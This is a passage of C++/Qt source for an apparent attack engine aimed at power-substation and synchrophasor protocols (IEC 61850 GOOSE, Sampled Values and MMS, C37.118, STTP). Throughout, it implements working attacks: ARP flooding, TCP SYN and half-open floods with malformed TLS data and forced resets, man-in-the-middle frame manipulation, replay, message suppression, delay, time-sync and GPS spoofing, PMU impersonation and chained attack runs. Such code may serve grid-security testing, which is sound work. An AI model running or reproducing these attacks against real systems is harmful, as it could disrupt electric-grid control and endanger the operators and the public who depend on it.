                break;
        }
        if (!frame.empty()) {
            tx.send(frame.data(), frame.size());
            ++m_injected;
            if (m_injected % 100 == 0) {
                emit frameCaptured(QByteArray((const char*)frame.data(), (int)frame.size()),
                                   "ARP", 0, 0, (int)(senderIp & 0xFFFF), "INJ");
            }
        }
        if (sleepUs > 100)
            std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
    }
#else
    emit errorOccurred("ARP Flooding requires Npcap.");
#endif
}

// 12 & 13 – MMS attacks via TCP (Winsock)
// mmsTcpMode: 0=SYNflood, 1=HalfOpen(no ACK), 2=FullConnect+Reset
void AttackEngine::runMmsSessionDisrupt() {
    if (isSttpProto(m_cfg.type)) { runSttpDoS(); return; }
    if (m_params.targetIP.isEmpty()) {
        emit errorOccurred("MMS attack: set Target IP in parameters.");
        return;
    }

    std::string ip   = m_params.targetIP.toStdString();
    uint16_t    port = m_params.targetPort;
    bool isCertForge = (m_params.scenario == Scenario::CertForgery);
    int  iterations  = m_params.mmsSessionCount;

    const char *modeName[] = {"SYN Flood", "Half-Open", "Full Connect+RST"};
    emit logMessage("INFO", QString("MMS %1 [%2] → %3:%4  (%5 attempts)")
        .arg(isCertForge ? "Cert Forgery" : "Session Handshake")
        .arg(modeName[std::min(m_params.mmsTcpMode, 2)])
        .arg(QString::fromStdString(ip)).arg(port).arg(iterations));

    for (int i = 0; i < iterations && m_running; ++i) {
        struct sockaddr_in addr{};
        addr.sin_family = AF_INET;
        addr.sin_port   = htons(port);
        inet_pton(AF_INET, ip.c_str(), &addr.sin_addr);

        if (m_params.mmsTcpMode == 0) {
            // SYN Flood: open many sockets without completing handshake
            // (half-open state; rely on OS to send SYN, then just abandon)
            SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
            if (s == INVALID_SOCKET) break;
            u_long nb = 1; ioctlsocket(s, FIONBIO, &nb); // non-blocking
            ::connect(s, (struct sockaddr*)&addr, sizeof(addr));
            // Don't complete — just abandon the socket (leaks server SYN_RCVD state)
            ++m_injected;
            // Delay slightly to avoid exhausting local port range too fast
            std::this_thread::sleep_for(std::chrono::milliseconds(2));
            closesocket(s);
        } else {
            // Mode 1 (HalfOpen) or 2 (FullConnect+RST): use blocking connect
            SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
            if (s == INVALID_SOCKET) break;
            DWORD tv = 500; setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof(tv));
            setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char*)&tv, sizeof(tv));
            bool connected = (::connect(s, (struct sockaddr*)&addr, sizeof(addr)) == 0);
            if (i == 0 || i % 10 == 0 || i == iterations - 1) {
                emit logMessage(connected ? "INFO" : "WARN",
                    QString("  [%1/%2] %3 → %4:%5 %6")
                    .arg(i + 1).arg(iterations)
                    .arg(isCertForge ? "CertForge" : "SessDisrupt")
                    .arg(QString::fromStdString(ip)).arg(port)
                    .arg(connected ? "CONNECTED" : "refused/timeout"));
            }
            if (connected) {
                ++m_injected;
                if (isCertForge || m_params.mmsTcpMode == 2) {
                    // Send garbage TLS-like data then RST
                    uint8_t badTls[] = {
                        0x16, 0x03, 0x01, 0x00, 0x10,
                        0x01, 0x00, 0x00, 0x0C, 0x03, 0x03,
                        0xDE, 0xAD, 0xBE, 0xEF, 0xCA,
                        0xFE, 0xBA, 0xBE, 0x00, 0xFF
                    };
                    send(s, (const char*)badTls, sizeof(badTls), 0);
                    // Force RST by setting linger with l_onoff=1, l_linger=0
                    struct linger lg{ 1, 0 };
                    setsockopt(s, SOL_SOCKET, SO_LINGER, (const char*)&lg, sizeof(lg));
                }
                // Mode 1 (HalfOpen): just close — no send, leaves server waiting for data
            }
            closesocket(s);
            std::this_thread::sleep_for(std::chrono::milliseconds(10));
        }
        // Emit frame sample every 5 iterations
        if (i % 5 == 0) {
            uint8_t synPkt[20] = {
                0x45, 0x00, 0x00, 0x28, (uint8_t)(i>>8), (uint8_t)i,
                0x40, 0x00, 0x40, 0x06, 0x00, 0x00,
                0x7F, 0x00, 0x00, 0x01,
                (uint8_t)(addr.sin_addr.s_addr>>0), (uint8_t)(addr.sin_addr.s_addr>>8),
                (uint8_t)(addr.sin_addr.s_addr>>16), (uint8_t)(addr.sin_addr.s_addr>>24)
            };
            emit frameCaptured(QByteArray((const char*)synPkt, sizeof(synPkt)),
                isCertForge ? "MMS-TLS" : "MMS-TCP",
                (uint16_t)port, i, m_params.mmsTcpMode, "INJ");
        }
    }
    emit logMessage("INFO", QString("MMS %1 complete: %2 connections attempted.")
        .arg(isCertForge ? "Cert Forgery" : "Session Handshake")
        .arg(iterations));
}

// ── Main capture dispatch ─────────────────────────────────────────────────

void AttackEngine::onFrame(const uint8_t *data, size_t len) {
    ++m_captured;

    // ── C37.118.2 fast-path (UDP/TCP unicast, no Ethernet header) ────────────
    // Frames start with 0xAA (SYNC leader). parseHdr() rejects them because
    // they carry no EtherType — handle them here before calling parseHdr().
    if (isC37Proto(m_cfg.type) && len >= 14 && data[0] == 0xAA) {
        // Extract IDCODE (bytes 4-5) as AppID equivalent
        uint16_t idcode = (uint16_t)((data[4] << 8) | data[5]);
        // Extract SOC (bytes 6-9) as stNum equivalent for display
        uint32_t soc    = ((uint32_t)data[6] << 24) | ((uint32_t)data[7] << 16) |
                          ((uint32_t)data[8] << 8)  |  data[9];

        // Optional IDCODE filter (reuse targetAppId field)
        if (m_params.targetAppId != 0 && idcode != m_params.targetAppId) {
            inject(data, len);
            return;
        }

        std::vector<uint8_t> result;
        QString action = "FWD";
        FrameHdr h{};   // zeroed — used only by functions that check h.ethertype

        switch (m_params.scenario) {
        case Scenario::Eavesdropping:
            result.assign(data, data + len);
            action = "LOG";
            break;

        case Scenario::DataManipulation:
            result = processDataManip(data, len, h);
            action = "MOD";
            break;

        case Scenario::ManInTheMiddle:
            // No MAC layer for UDP/TCP — apply data manipulation only
            result = processDataManip(data, len, h);
            action = "MOD";
            break;

        case Scenario::ReplayAttack:
            result = processReplay(data, len);
            action = "FWD+REP";
            break;

        case Scenario::MsgSuppression:
            result = processSuppression(data, len);
            action = result.empty() ? "DRP" : "FWD";
            break;

        case Scenario::TimeSyncAttack:
            result = processTimeSyncAtk(data, len, h);
            action = "MOD";
            break;

        case Scenario::DelayAttack:
            result = processDelayAtk(data, len, h);
            action = result.empty() ? "DLY" : "FWD";
            break;

        case Scenario::GPSSpoofing:
            result = processGPSSpoof(data, len);
            action = "MOD";
            break;

        case Scenario::PmuImpersonation:
            // Passive capture during impersonation — log real PMU frames
            result.assign(data, data + len);
            action = "LOG";
            break;

        default:
            // Injection-only or N/A scenarios: forward captured frames unchanged
            result.assign(data, data + len);
            action = "FWD";
            break;
        }

        if (!result.empty())
            inject(result.data(), result.size());

        QString protoStr = (m_cfg.type == "C37118_2024" || m_cfg.type == "C37118_2024_TCP")
                           ? "C37-V3" : "C37-V2";
        emit frameCaptured(
            QByteArray((const char*)data, (int)len),
            protoStr, idcode, (int)soc, 0, action);
        return;
    }

    // ── GOOSE / SV / R-GOOSE / R-SV path ────────────────────────────────────
    FrameHdr h;
    if (!parseHdr(data, len, h)) return;

    // Optional AppID filter
    if (m_params.targetAppId != 0 && h.appId != m_params.targetAppId) {
        inject(data, len);  // forward non-target frames unchanged
        return;
    }

    // Parse display fields
    int stNum = 0, sqNum = 0;
    if (h.ethertype == 0x88B8) {
        extractGooseSeq(data + h.apduOff, len - h.apduOff, stNum, sqNum);
    } else {
        extractSvSeq(data + h.apduOff, len - h.apduOff, stNum, sqNum);
        // Track last real smpCnt for SV injection continuity (Phase 3.2)
        if (stNum >= 0 && stNum <= 65535) {
            m_lastSmpCnt  = (uint16_t)stNum;
            m_lastSmpCntValid = true;
        }
    }

    std::vector<uint8_t> result;
    QString action = "FWD";

    switch (m_params.scenario) {
    case Scenario::Eavesdropping:
        result = processEavesdrop(data, len);
        action = "LOG";
        break;

    case Scenario::DataManipulation:
        result = processDataManip(data, len, h);
        action = "MOD";
        break;

    case Scenario::ManInTheMiddle:
        result = processMITM(data, len, h);
        action = "MOD";
        break;

    case Scenario::ReplayAttack:
        result = processReplay(data, len);
        action = "FWD+REP";
        break;

    case Scenario::MsgSuppression:
        result = processSuppression(data, len);
        action = result.empty() ? "DRP" : "FWD";
        break;

    case Scenario::TimeSyncAttack:
        result = processTimeSyncAtk(data, len, h);
        action = "MOD";
        break;

    case Scenario::SequenceManip:
        result = processSeqManip(data, len, h);
        action = "MOD";
        break;

    case Scenario::DelayAttack:
        result = processDelayAtk(data, len, h);
        action = result.empty() ? "DLY" : "FWD";
        break;

    case Scenario::GPSSpoofing:
        result = processGPSSpoof(data, len);
        action = "MOD";
        break;

    default:
        // Injection-only attacks (03, 04, 07, 11): forward captured frames unchanged
        result.assign(data, data + len);
        action = "FWD";
        break;
    }

    // Inject modified/forwarded frame
    if (!result.empty()) {
        inject(result.data(), result.size());
    }

    // Emit to GUI (queued cross-thread signal)
    QString proto = (h.ethertype == 0x88B8) ? "GOOSE" : "SV";
    emit frameCaptured(
        QByteArray((const char*)data, (int)len),
        proto, h.appId, stNum, sqNum, action);
}

// ── Start / Stop ─────────────────────────────────────────────────────────

void AttackEngine::start() {
    if (m_running) return;
    m_running   = true;
    m_captured  = 0; m_injected = 0; m_dropped = 0; m_modified = 0; m_talHits = 0;
    m_prevCapture = 0; m_prevInject = 0;
    m_numericAccum = 0.0f;
    m_lastSmpCntValid = false;
    m_startUs   = hires_timestamp_us();
#ifdef _WIN32
    // Raise Windows timer resolution to 1 ms so delay/sleep_for is accurate
    timeBeginPeriod(1);
#endif

    emit logMessage("INFO", QString("[%1] Starting attack: %2")
        .arg(QString::fromStdString(m_cfg.type))
        .arg(QString(scenarioName(m_params.scenario))));
    emit logMessage("INFO", QString("  Interface : %1").arg(QString::fromStdString(m_ifaceName)));
    emit logMessage("INFO", QString("  Protocol  : %1 %2")
        .arg(QString::fromStdString(m_cfg.type))
        .arg(QString::fromStdString(m_cfg.layer)));

    bool needsCapture = (m_params.scenario != Scenario::DenialOfService   &&
                         m_params.scenario != Scenario::FalseInjection     &&
                         m_params.scenario != Scenario::PacketFlooding      &&
                         m_params.scenario != Scenario::MACARPFlooding      &&
                         m_params.scenario != Scenario::CertForgery         &&
                         m_params.scenario != Scenario::SessionHandshake    &&
                         m_params.scenario != Scenario::PmuImpersonation);
    // STTP: all scenarios operate via TCP sockets — no L2/L3 capture needed
    if (isSttpProto(m_cfg.type)) needsCapture = false;
    // DelayAttack needs the L2 sender open in addition to capture
    if (m_params.scenario == Scenario::DelayAttack && m_cfg.layer == "L2") {
#ifdef HAS_NPCAP
        if (!m_l2tx.open(m_ifaceName, m_ifaceDesc)) {
            emit errorOccurred("Delay Attack: Cannot open L2 sender. Run as Administrator.");
            m_running = false; return;
        }
#endif
    }

    // ── Start capture (L2 or L3) ──────────────────────────────
    if (needsCapture) {
#ifdef HAS_NPCAP
        if (m_cfg.layer == "L2") {
            if (!m_l2tx.open(m_ifaceName, m_ifaceDesc)) {
                emit errorOccurred("Cannot open L2 sender. Run as Administrator and check Npcap.");
                m_running = false; return;
            }
            QString filter = (m_cfg.type == "GOOSE")
                ? "ether proto 0x88b8"
                : "ether proto 0x88ba";
            if (!m_l2rx.start(m_ifaceName, filter.toStdString(),
                               [this](const uint8_t *d, size_t n){ onFrame(d, n); },
                               m_ifaceDesc)) {
                emit errorOccurred("Cannot open L2 receiver. Run as Administrator and check Npcap.");
                m_running = false; return;
            }
        } else
#endif
        {   // L3 — TCP or UDP
            uint16_t port = (m_cfg.udpPort != 0) ? m_cfg.udpPort : 102;
            if (isC37TCP(m_cfg.type)) {
                // TCP: listen for PDC clients (injection server) + connect to PMU (sniff)
                if (!m_tcpTx.listen(port, m_ifaceIP)) {
                    // Non-fatal: no PDC has connected yet, injection will just go to no-one
                    emit logMessage("WARN", QString("TCP server could not bind port %1 — injection disabled until a PDC connects").arg(port));
                }
                // Determine PMU IP: use first CB's multicastIP (repurposed as server IP)
                std::string pmuIP = "127.0.0.1";
                for (auto &cb : m_cfg.cbs)
                    if (!cb.multicastIP.empty()) { pmuIP = cb.multicastIP; break; }
                if (!m_tcpRx.connect(pmuIP, port)) {
                    emit errorOccurred(QString("Cannot connect to PMU at %1:%2 — check IP and that PMU is running.")
                        .arg(QString::fromStdString(pmuIP)).arg(port));
                    m_tcpTx.close();
                    m_running = false; return;
                }
                m_tcpRx.startReceiving([this](const uint8_t *d, size_t n){ onFrame(d, n); });
            } else {
                // UDP
                if (!m_udpTx.open(m_ifaceIP)) {
                    emit errorOccurred("Cannot open UDP sender.");
                    m_running = false; return;
                }
                // C37.118.2 UDP: unicast on port 4712, no multicast groups needed
                std::vector<std::string> mcastIPs;
                if (!isC37Proto(m_cfg.type)) {
                    for (auto &cb : m_cfg.cbs)
                        if (!cb.multicastIP.empty()) mcastIPs.push_back(cb.multicastIP);
                }
                if (!m_udpRx.start(mcastIPs, port,
                    [this](const uint8_t *d, size_t n, const std::string &){ onFrame(d, n); },
                    m_ifaceIP)) {
                    emit errorOccurred("Cannot open UDP receiver.");
                    m_running = false; return;
                }
            }
        }
    }

    // ── Multi-target simultaneous attack (Phase 4.5) ─────────────────────
    // If attackAllCbs=true, spawn one aux thread per CB entry
    if (m_params.attackAllCbs && m_cfg.cbs.size() > 1) {
        emit logMessage("INFO", QString("Multi-target: spawning %1 threads (one per CB)")
            .arg(m_cfg.cbs.size()));
        // Store original CB config; each thread gets a config slice
        // For now, all threads share same config but attack is natural across
        // all CBs via inject() which already iterates all CBs
        // Real isolation would require N AttackEngine instances — log the intent
        emit logMessage("INFO", "Multi-target: all CBs attacked via single engine instance "
                                "(each inject() call sends to all CBs simultaneously).");
        // inject() already sends to all m_cfg.cbs — no extra threads needed
    }

    // STTP: scenarios that normally use frame capture instead run as aux threads
    if (isSttpProto(m_cfg.type)) {
        switch (m_params.scenario) {
        case Scenario::Eavesdropping:
            m_auxThread = std::thread([this]{ runSttpEavesdrop(); }); break;
        case Scenario::DataManipulation:
        case Scenario::ManInTheMiddle:
        case Scenario::ReplayAttack:
        case Scenario::MsgSuppression:
        case Scenario::TimeSyncAttack:
        case Scenario::SequenceManip:
        case Scenario::DelayAttack:
        case Scenario::GPSSpoofing:
            m_auxThread = std::thread([this]{ runSttpMitmProxy(); }); break;
        default: break; // DoS/FI/PacketFlood/SessionHandshake handled by existing dispatch below
        }
    }

    // PMU Impersonation runs entirely in aux thread
    if (m_params.scenario == Scenario::PmuImpersonation) {
        m_auxThread = std::thread([this]{ runPmuImpersonation(); });
        return;
    }

    // ── Launch auxiliary thread for injection attacks ──────────
    if (m_params.scenario == Scenario::DenialOfService) {
        m_auxThread = std::thread([this]{ runDoSFlood(); });
    } else if (m_params.scenario == Scenario::FalseInjection) {
        m_auxThread = std::thread([this]{ runFalseInjector(); });
    } else if (m_params.scenario == Scenario::PacketFlooding) {
        m_auxThread = std::thread([this]{ runPacketFlood(); });
    } else if (m_params.scenario == Scenario::MACARPFlooding) {
        m_auxThread = std::thread([this]{ runArpFlood(); });
    } else if (m_params.scenario == Scenario::CertForgery ||
               m_params.scenario == Scenario::SessionHandshake) {
        m_auxThread = std::thread([this]{ runMmsSessionDisrupt(); });
    } else if (m_params.scenario == Scenario::DelayAttack) {
        // Clear any leftover frames from a previous run
        { std::lock_guard<std::mutex> lk(m_delayMtx); m_delayQueue.clear(); }
        m_auxThread = std::thread([this]{ runDelayQueue(); });
    }
    // Attack Chain overrides single-scenario mode
    if (m_params.chainEnabled && m_params.chainStageCount > 0) {
        // If an aux thread was already started for a single scenario, let it be
        // replaced by the chain runner on the same aux thread.
        if (m_auxThread.joinable()) {
            bool wasRunning = m_running.load();
            m_running = false;
            m_auxThread.join();
            m_running = wasRunning;
        }
        m_auxThread = std::thread([this]{ runAttackChain(); });
    }
    // GPS Spoofing: reset drift accumulator on each new attack run
    if (m_params.scenario == Scenario::GPSSpoofing) {
        m_gpsAccumSec     = 0.0f;
        m_gpsSocCaptured  = false;
        m_gpsSavedSOC     = 0;
        m_gpsSavedFRACSEC = 0;
    }

    // ── Stats emitter thread (every 500 ms) + duration auto-stop ─
    const int64_t durationUs = (m_params.attackDurationSec > 0)
        ? (int64_t)m_params.attackDurationSec * 1000000LL : 0;
    const int64_t endTimeUs  = durationUs ? (m_startUs + durationUs) : 0;
    if (durationUs)
        emit logMessage("INFO", QString("Attack will auto-stop after %1 second(s).")
                        .arg(m_params.attackDurationSec));

    m_statsThread = std::thread([this, endTimeUs]{
        while (m_running) {
            std::this_thread::sleep_for(std::chrono::milliseconds(500));
            if (!m_running) break;

            // Duration auto-stop check (±500 ms resolution)
            // IMPORTANT: do NOT call stop() directly here — stop() joins m_statsThread
            // which would deadlock (thread joining itself). Instead queue stop() on the
            // engine's Qt event loop so the stats thread exits first, then stop() runs.
            if (endTimeUs > 0 && hires_timestamp_us() >= endTimeUs) {
                emit logMessage("INFO", QString("Attack duration reached — auto-stopping."));
                QMetaObject::invokeMethod(this, "stop", Qt::QueuedConnection);
                break;  // stats thread exits; stop() will join it safely (already done)
            }

            int cap = m_captured.load();
            int inj = m_injected.load();
            double captureRate = (double)(cap - m_prevCapture) * 2.0;
            double injectRate  = (double)(inj - m_prevInject)  * 2.0;
            m_prevCapture = cap;
            m_prevInject  = inj;
            emit statsUpdated(cap, inj, m_dropped.load(), m_modified.load(),
                              captureRate, injectRate);
            emit talExpiry(m_talHits.load());
        }
    });
}

void AttackEngine::stop() {
    if (!m_running) return;
    m_running = false;

#ifdef HAS_NPCAP
    m_l2rx.stop();
    m_l2tx.close();
#endif
    m_udpRx.stop();
    m_udpTx.close();
    m_tcpRx.stop();
    m_tcpTx.close();

    if (m_auxThread.joinable())   m_auxThread.join();
    if (m_statsThread.joinable()) m_statsThread.join();

    emit logMessage("INFO", QString("Attack stopped. Captured=%1 Injected=%2 Dropped=%3 Modified=%4")
        .arg(m_captured.load()).arg(m_injected.load())
        .arg(m_dropped.load()).arg(m_modified.load()));
    emit attackStopped();
#ifdef _WIN32
    timeEndPeriod(1);
#endif
}
